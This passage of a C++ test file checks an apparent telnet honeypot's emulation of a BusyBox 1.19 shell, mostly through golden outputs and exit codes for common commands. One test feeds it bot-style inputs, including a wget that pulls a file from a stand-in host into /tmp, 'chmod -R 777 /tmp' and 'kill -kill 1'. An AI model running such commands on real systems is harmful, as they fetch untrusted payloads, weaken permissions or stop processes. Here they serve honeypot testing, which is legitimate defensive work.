Usage: rm [-irf] FILE...

Remove (unlink) FILEs

	-i	Always prompt before removing
	-f	Never prompt
	-R,-r	Recurse

)gold",
     1},
    {R"gold(mkdir /nx/y)gold",
     R"gold()gold",
     R"gold(mkdir: can't create directory '/nx/y': No such file or directory
)gold",
     1},
    {R"gold(mkdir)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: mkdir [-m MODE] [-p] DIRECTORY...

Create DIRECTORY

	-m MODE	Mode
	-p	No error if exists; make parent directories as needed

)gold",
     1},
    {R"gold(cp /nx /tmp/a)gold",
     R"gold()gold",
     R"gold(cp: can't stat '/nx': No such file or directory
)gold",
     1},
    {R"gold(cp)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: cp [-arPLHpfinlsTu] SOURCE DEST
or: cp [-arPLHpfinlsu] SOURCE... { -t DIRECTORY | DIRECTORY }

Copy SOURCEs to DEST

	-a	Same as -dpR
	-R,-r	Recurse
	-d,-P	Preserve symlinks (default if -R)
	-L	Follow all symlinks
	-H	Follow symlinks on command line
	-p	Preserve file attributes if possible
	-f	Overwrite
	-i	Prompt before overwrite
	-n	Don't overwrite
	-l,-s	Create (sym)links
	-T	Refuse to copy if DEST is a directory
	-t DIR	Copy all SOURCEs into DIR
	-u	Copy only newer files

)gold",
     1},
    {R"gold(mv /nx /tmp/a)gold",
     R"gold()gold",
     R"gold(mv: can't rename '/nx': No such file or directory
)gold",
     1},
    {R"gold(mv)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: mv [-finT] SOURCE DEST
or: mv [-fin] SOURCE... { -t DIRECTORY | DIRECTORY }

Rename SOURCE to DEST, or move SOURCEs to DIRECTORY

	-f	Don't prompt before overwriting
	-i	Interactive, prompt before overwrite
	-n	Don't overwrite an existing file
	-T	Refuse to move if DEST is a directory
	-t DIR	Move all SOURCEs into DIR

)gold",
     1},
    {R"gold(touch /nx/y)gold",
     R"gold()gold",
     R"gold(touch: /nx/y: No such file or directory
)gold",
     1},
    {R"gold(chmod 777 /nx)gold",
     R"gold()gold",
     R"gold(chmod: /nx: No such file or directory
)gold",
     1},
    {R"gold(chmod)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: chmod [-Rcvf] MODE[,MODE]... FILE...

MODE is octal number (bit pattern sstrwxrwxrwx) or [ugoa]{+|-|=}[rwxXst]

	-R	Recurse
	-c	List changed files
	-v	Verbose
	-f	Hide errors

)gold",
     1},
    {R"gold(chown root /nx)gold",
     R"gold()gold",
     R"gold(chown: /nx: No such file or directory
)gold",
     1},
    {R"gold(ln -s)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: ln [-sfnbtv] [-S SUF] TARGET... LINK|DIR

Create a link LINK or DIR/TARGET to the specified TARGET(s)

	-s	Make symlinks instead of hardlinks
	-f	Remove existing destinations
	-n	Don't dereference symlinks - treat like normal file
	-b	Make a backup of the target (if exists) before link operation
	-S SUF	Use suffix instead of ~ when making backup files
	-T	Treat LINK as a file, not DIR
	-v	Verbose

)gold",
     1},
    {R"gold(ln /nx /tmp/z)gold",
     R"gold()gold",
     R"gold(ln: /nx: No such file or directory
)gold",
     1},
    {R"gold(head /nx)gold",
     R"gold()gold",
     R"gold(head: /nx: No such file or directory
)gold",
     1},
    {R"gold(head -n x /etc/passwd)gold",
     R"gold()gold",
     R"gold(head: invalid number 'x'
)gold",
     1},
    {R"gold(wc /nx)gold",
     R"gold()gold",
     R"gold(wc: /nx: No such file or directory
)gold",
     1},
    {R"gold(sort /nx)gold",
     R"gold()gold",
     R"gold(sort: /nx: No such file or directory
)gold",
     2},
    {R"gold(uniq /nx)gold",
     R"gold()gold",
     R"gold(uniq: can't open '/nx': No such file or directory
)gold",
     1},
    {R"gold(grep x /nx)gold",
     R"gold()gold",
     R"gold(grep: /nx: No such file or directory
)gold",
     2},
    {R"gold(grep)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: grep [-HhnlLoqvsrRiwFEz] [-m N] [-A|B|C N] { PATTERN | -e PATTERN... | -f FILE... } [FILE]...

Search for PATTERN in FILEs (or stdin)

	-H	Add 'filename:' prefix
	-h	Do not add 'filename:' prefix
	-n	Add 'line_no:' prefix
	-l	Show only names of files that match
	-L	Show only names of files that don't match
	-c	Show only count of matching lines
	-o	Show only the matching part of line
	-q	Quiet. Return 0 if PATTERN is found, 1 otherwise
	-v	Select non-matching lines
	-s	Suppress open and read errors
	-r	Recurse
	-R	Recurse and dereference symlinks
	-i	Ignore case
	-w	Match whole words only
	-x	Match whole lines only
	-F	PATTERN is a literal (not regexp)
	-E	PATTERN is an extended regexp
	-z	NUL terminated input
	-m N	Match up to N times per file
	-A N	Print N lines of trailing context
	-B N	Print N lines of leading context
	-C N	Same as '-A N -B N'
	-e PTRN	Pattern to match
	-f FILE	Read pattern from file

)gold",
     2},
    {R"gold(sed p /nx)gold",
     R"gold()gold",
     R"gold(sed: /nx: No such file or directory
)gold",
     1},
    {R"gold(sed)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: sed [-i[SFX]] [-nrE] [-f FILE]... [-e CMD]... [FILE]...
or: sed [-i[SFX]] [-nrE] CMD [FILE]...

	-e CMD	Add CMD to sed commands to be executed
	-f FILE	Add FILE contents to sed commands to be executed
	-i[SFX]	Edit files in-place (otherwise write to stdout)
		Optionally back files up, appending SFX
	-n	Suppress automatic printing of pattern space
	-r,-E	Use extended regex syntax

If no -e or -f, the first non-option argument is the sed command string.
Remaining arguments are input files (stdin if none).

)gold",
     1},
    {R"gold(awk 1 /nx)gold",
     R"gold()gold",
     R"gold(awk: /nx: No such file or directory
)gold",
     1},
    {R"gold(cut -f1 /nx)gold",
     R"gold()gold",
     R"gold(cut: /nx: No such file or directory
)gold",
     1},
    {R"gold(cut)gold",
     R"gold()gold",
     R"gold(cut: expected a list of bytes, characters, or fields
)gold",
     1},
    {R"gold(md5sum /nx)gold",
     R"gold()gold",
     R"gold(md5sum: can't open '/nx': No such file or directory
)gold",
     1},
    {R"gold(tar xf /nx)gold",
     R"gold()gold",
     R"gold(tar: can't open '/nx': No such file or directory
)gold",
     1},
    {R"gold(dd if=/nx)gold",
     R"gold()gold",
     R"gold(dd: can't open '/nx': No such file or directory
)gold",
     1},
    {R"gold(expr)gold",
     R"gold()gold",
     R"gold(expr: too few arguments
)gold",
     2},
    {R"gold(kill)gold",
     R"gold()gold",
     R"gold(sh: you need to specify whom to kill
)gold",
     1},
    {R"gold(echo hi | tee /nx/y)gold",
     R"gold(hi
)gold",
     R"gold(tee: /nx/y: No such file or directory
)gold",
     1},
    {R"gold(tr)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: tr [-cds] STRING1 [STRING2]

Translate, squeeze, or delete characters from stdin, writing to stdout

	-c	Take complement of STRING1
	-d	Delete input characters coded STRING1
	-s	Squeeze multiple output characters of STRING2 into one character

)gold",
     1},
    {R"gold(basename)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: basename FILE [SUFFIX] | -a FILE... | -s SUFFIX FILE...

Strip directory path and SUFFIX from FILE

	-a		All arguments are FILEs
	-s SUFFIX	Remove SUFFIX (implies -a)

)gold",
     1},
    {R"gold(dirname)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: dirname FILENAME

Strip non-directory suffix from FILENAME

)gold",
     1},
    {R"gold(which)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: which [-a] COMMAND...

Locate COMMAND

	-a	Show all matches

)gold",
     1},
    {R"gold(whoami x)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: whoami 

Print the user name associated with the current effective user id

)gold",
     1},
    {R"gold(hostname -z)gold",
     R"gold()gold",
     R"gold(hostname: invalid option -- 'z'
BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: hostname [-sidf] [HOSTNAME | -F FILE]

Show or set hostname or DNS domain name

	-s	Short
	-i	Addresses for the hostname
	-d	DNS domain name
	-f	Fully qualified domain name
	-F FILE	Use FILE's content as hostname

)gold",
     1},
    {R"gold(uname -z)gold",
     R"gold()gold",
     R"gold(uname: invalid option -- 'z'
BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: uname [-amnrspvio]

Print system information

	-a	Print all
	-m	Machine (hardware) type
	-n	Hostname
	-r	Kernel release
	-s	Kernel name (default)
	-p	Processor type
	-v	Kernel version
	-i	Hardware platform
	-o	OS name

)gold",
     1},
    {R"gold(netstat -z)gold",
     R"gold()gold",
     R"gold(netstat: invalid option -- 'z'
BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: netstat [-ral] [-tuwx] [-en]

Display networking information

	-r	Routing table
	-a	All sockets
	-l	Listening sockets
		Else: connected sockets
	-t	TCP sockets
	-u	UDP sockets
	-w	Raw sockets
	-x	Unix sockets
		Else: all socket types
	-e	Other/more information
	-n	Don't resolve names

)gold",
     1},
    {R"gold(seq)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: seq [-w] [-s SEP] [FIRST [INC]] LAST

Print numbers from FIRST to LAST, in steps of INC.
FIRST, INC default to 1.

	-w	Pad to last with leading zeros
	-s SEP	String separator

)gold",
     1},
    {R"gold(yes x | head -2)gold",
     R"gold(x
x
)gold",
     R"gold()gold",
     0},
    {R"gold(cat --help)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: cat [-nbvteA] [FILE]...

Print FILEs to stdout

	-n	Number output lines
	-b	Number nonempty lines
	-v	Show nonprinting characters as ^x or M-x
	-t	...and tabs as ^I
	-e	...and end lines with $
	-A	Same as -vte

)gold",
     1},
    {R"gold(ls --version)gold",
     R"gold()gold",
     R"gold(ls: unrecognized option '--version'
BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: ls [-1AaCxdLHRFplinshrSXvctu] [-w WIDTH] [FILE]...

List directory contents

	-1	One column output
	-a	Include names starting with .
	-A	Like -a, but exclude . and ..
	-x	List by lines
	-d	List directory names, not contents
	-L	Follow symlinks
	-H	Follow symlinks on command line
	-R	Recurse
	-p	Append / to directory names
	-F	Append indicator (one of */=@|) to names
	-l	Long format
	-i	List inode numbers
	-n	List numeric UIDs and GIDs instead of names
	-s	List allocated blocks
	-lc	List ctime
	-lu	List atime
	--full-time	List full date/time
	-h	Human readable sizes (1K 243M 2G)
	--group-directories-first
	-S	Sort by size
	-X	Sort by extension
	-v	Sort by version
	-t	Sort by mtime
	-tc	Sort by ctime
	-tu	Sort by atime
	-r	Reverse sort order
	-w N	Format N columns wide
	--color[={always,never,auto}]

)gold",
     1},
    {R"gold(md5sum)gold",
     R"gold(d41d8cd98f00b204e9800998ecf8427e  -
)gold",
     R"gold()gold",
     0},
    {R"gold(tee -z)gold",
     R"gold()gold",
     R"gold(tee: invalid option -- 'z'
BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: tee [-ai] [FILE]...

Copy stdin to each FILE, and also to stdout

	-a	Append to the given FILEs, don't overwrite
	-i	Ignore interrupt signals (SIGINT)

)gold",
     1},
    // BusyBox 1.19's uptime reads no options (uptime.c: "getopt not
    // needed"), so a bad one changes nothing. 1.36, which made the
    // goldens, refuses it; the device is 1.19.
    {R"gold(uptime -z >/dev/null; echo $?)gold", R"gold(0
)gold", R"gold()gold", 0},
    {R"gold(head -z)gold",
     R"gold()gold",
     R"gold(head: invalid option -- 'z'
BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: head [OPTIONS] [FILE]...

Print first 10 lines of FILEs (or stdin).
With more than one FILE, precede each with a filename header.

	-n N[bkm]	Print first N lines
	-n -N[bkm]	Print all except N last lines
	-c [-]N[bkm]	Print first N bytes
			(b:*512 k:*1024 m:*1024^2)
	-q		Never print headers
	-v		Always print headers

)gold",
     1},
    {R"gold(true --help)gold",
     R"gold()gold",
     R"gold()gold",
     0},
    // trap, jobs, fg, bg, wait and getopts, with no job running.
    {R"gold(trap -- x -1; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: trap: line 0: -1: invalid signal specification
)gold",
     0},
    {R"gold(set -- -a; OPTIND=5; getopts a v; echo $? $v $OPTIND)gold",
     R"gold(0 a 2
)gold",
     R"gold()gold",
     0},
    {R"gold(OPTERR=0; getopts a v -z; echo $? $v)gold",
     R"gold(0 ?
)gold",
     R"gold()gold",
     0},
    {R"gold(trap 'echo bye' EXIT; echo hi)gold",
     R"gold(hi
bye
)gold",
     R"gold()gold",
     0},
    {R"gold(fg; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: fg: line 0: No current job
)gold",
     0},
    {R"gold(fg %1; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: fg: line 0: %1: no such job
)gold",
     0},
    {R"gold(bg; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: bg: line 0: No current job
)gold",
     0},
    {R"gold(jobs; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(jobs %1; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: jobs: line 0: %1: no such job
)gold",
     0},
    {R"gold(wait; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(wait 123; echo $?)gold",
     R"gold(127
)gold",
     R"gold()gold",
     0},
    {R"gold(wait %1; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: wait: line 0: %1: no such job
)gold",
     0},
    {R"gold(wait x; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: wait: line 0: Illegal number: x
)gold",
     0},
    {R"gold(trap "echo hi" INT TERM; trap; trap - INT TERM)gold",
     R"gold(trap -- 'echo hi' INT
trap -- 'echo hi' TERM
)gold",
     R"gold()gold",
     0},
    {R"gold(trap '' 1; trap "it's" 2; trap; trap - 1 2)gold",
     R"gold(trap -- '' HUP
trap -- 'it'"'"'s' INT
)gold",
     R"gold()gold",
     0},
    {R"gold(trap x FOO; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: trap: line 0: FOO: invalid signal specification
)gold",
     0},
    {R"gold(trap INT; trap; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(getopts; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: getopts: line 0: usage: getopts optstring var [arg]
)gold",
     0},
    {R"gold(set -- -a -b x -c; while getopts ab: o; do echo "$o ${OPTARG-unset} $OPTIND"; done; echo "end $o $OPTIND")gold",
     R"gold(a  2
b x 4
? unset 5
end ? 5
)gold",
     R"gold(Illegal option -c
)gold",
     0},
    {R"gold(set -- -b; getopts ab: o; echo "$? $o ${OPTARG-unset}")gold",
     R"gold(0 ? unset
)gold",
     R"gold(No arg for -b option
)gold",
     0},
    {R"gold(set -- -ax; getopts :b o; echo "$? $o ${OPTARG-unset}")gold",
     R"gold(0 ? a
)gold",
     R"gold()gold",
     0},
    {R"gold(getopts a o -a; echo "$? $o $OPTIND")gold",
     R"gold(0 a 2
)gold",
     R"gold()gold",
     0},
    {R"gold(set -- -abfoo -- z; while getopts ab: o; do echo "$o ${OPTARG-u} $OPTIND"; done; echo "end $OPTIND")gold",
     R"gold(a  2
b foo 2
end 3
)gold",
     R"gold()gold",
     0},
});
// clang-format on

std::string quoted(const std::string& text) {
    std::string out = "'";
    for (const char c : text) {
        if (c == '\'') {
            out += "'\\''";
        } else {
            out += c;
        }
    }
    return out + "'";
}

Shell make_device() {
    static const CommandRegistry kRegistry = arapuca::telnet::busybox_registry();
    ShellContext context;
    context.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/telnet_filesystem.yaml");
    context.interactive = false;
    context.persona = Persona::Busybox;
    context.cwd = "/root";
    // The goldens were recorded on a BusyBox whose root was writable; the
    // camera's read only cramfs is tested on its own, not through them.
    context.vfs.set_generated("/proc/mounts", "rootfs / rootfs rw 0 0\n");
    return {kRegistry, std::move(context)};
}

class AshParity : public ::testing::TestWithParam<Case> {};

TEST_P(AshParity, MatchesRealBusybox) {
    Shell shell = make_device();
    const Case& row = GetParam();
    const auto result = shell.execute("sh -c " + quoted(row.script));
    EXPECT_EQ(row.out, result.output) << row.script;
    EXPECT_EQ(row.err, result.error) << row.script;
    EXPECT_EQ(row.status, result.status) << row.script;
}

INSTANTIATE_TEST_SUITE_P(Scripts, AshParity, ::testing::ValuesIn(kCases));

/// At the login prompt ash names no line, and an error ends the line, not
/// the session.
TEST(AshLogin, ErrorsEndTheLineNotTheSession) {
    static const CommandRegistry kRegistry = arapuca::telnet::busybox_registry();
    ShellContext context;
    context.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/telnet_filesystem.yaml");
    context.interactive = true;
    context.persona = Persona::Busybox;
    Shell shell(kRegistry, std::move(context));

    auto result = shell.execute("echo $((1/0)); echo after");
    EXPECT_EQ("-sh: divide by zero\n", result.output);
    EXPECT_FALSE(result.exit_requested);

    result = shell.execute("shift x; echo after");
    EXPECT_EQ("-sh: shift: Illegal number: x\n", result.output);
    EXPECT_FALSE(result.exit_requested);

    result = shell.execute("cd /nx");
    EXPECT_EQ("-sh: cd: can't cd to /nx: No such file or directory\n", result.output);

    result = shell.execute("fi");
    EXPECT_EQ("-sh: syntax error: unexpected \"fi\"\n", result.output);

    result = shell.execute(R"(echo {a,b} $'x' "a\tb")");
    EXPECT_EQ("{a,b} x a\\tb\n", result.output);
    EXPECT_EQ("a b\n", shell.execute("set -o braceexpand; echo {a,b}").output);
    EXPECT_EQ("{a,b}\n", shell.execute("set +o braceexpand; echo {a,b}").output);
    // A range is a brace expansion too, so it stays literal by default:
    // real BusyBox ash expands neither form (dash, of the same lineage,
    // prints both literally), and the opt-in expands both.
    EXPECT_EQ("{1..3}\n", shell.execute("echo {1..3}").output);
    EXPECT_EQ("1 2 3\n", shell.execute("set -o braceexpand; echo {1..3}").output);
    EXPECT_EQ("{1..3}\n", shell.execute("set +o braceexpand; echo {1..3}").output);

    // An error in a subshell ends the subshell, and the line goes on.
    result = shell.execute("(shift x); x=$(shift x); echo after $?");
    EXPECT_EQ("-sh: shift: Illegal number: x\n-sh: shift: Illegal number: x\nafter 2\n",
              result.output);

    result = shell.execute("gcc; python3; sudo id; command -v sudo; echo $?");
    EXPECT_EQ("-sh: gcc: not found\n-sh: python3: not found\n-sh: sudo: not found\n127\n",
              result.output);
}

/// Options and operands bots use, which a strict reading of the usage
/// texts would refuse.
TEST(AshLogin, AppletsTakeWhatBotsSend) {
    Shell shell = make_device();
    for (const char* line : {"wget --no-check-certificate -O /tmp/a http://198.51.100.7/a",
                             "tar -czf /tmp/a.tgz /etc/hostname",
                             "rm -f",
                             "rm -rfv /tmp/a.tgz",
                             "chmod -x /etc/hostname",
                             "seq -5 -3",
                             "kill -kill 1",
                             "kill -- 1",
                             "ps -ef",
                             "uname -a",
                             "chmod -R 777 /tmp"}) {
        const auto result = shell.execute(line);
        EXPECT_EQ(result.error.find("Usage:"), std::string::npos) << line << result.error;
        EXPECT_EQ(result.error.find("invalid option"), std::string::npos) << line;
    }
}

/// The busybox applet with no arguments shows the 1.19 banner and its
/// applets; --list gives them one to a line.
TEST(AshLogin, BusyboxListsItsApplets) {
    Shell shell = make_device();
    auto result = shell.execute("busybox");
    EXPECT_TRUE(result.output.starts_with(
        "BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.\nCopyright (C) 1998-2011"));
    EXPECT_NE(result.output.find("Currently defined functions:\n\t[, [[, ash, awk,"),
              std::string::npos);

    result = shell.execute("busybox --list | head -3; busybox --list | grep -c .");
    EXPECT_EQ("[\n[[\nash\n75\n", result.output);
}

}  // namespace
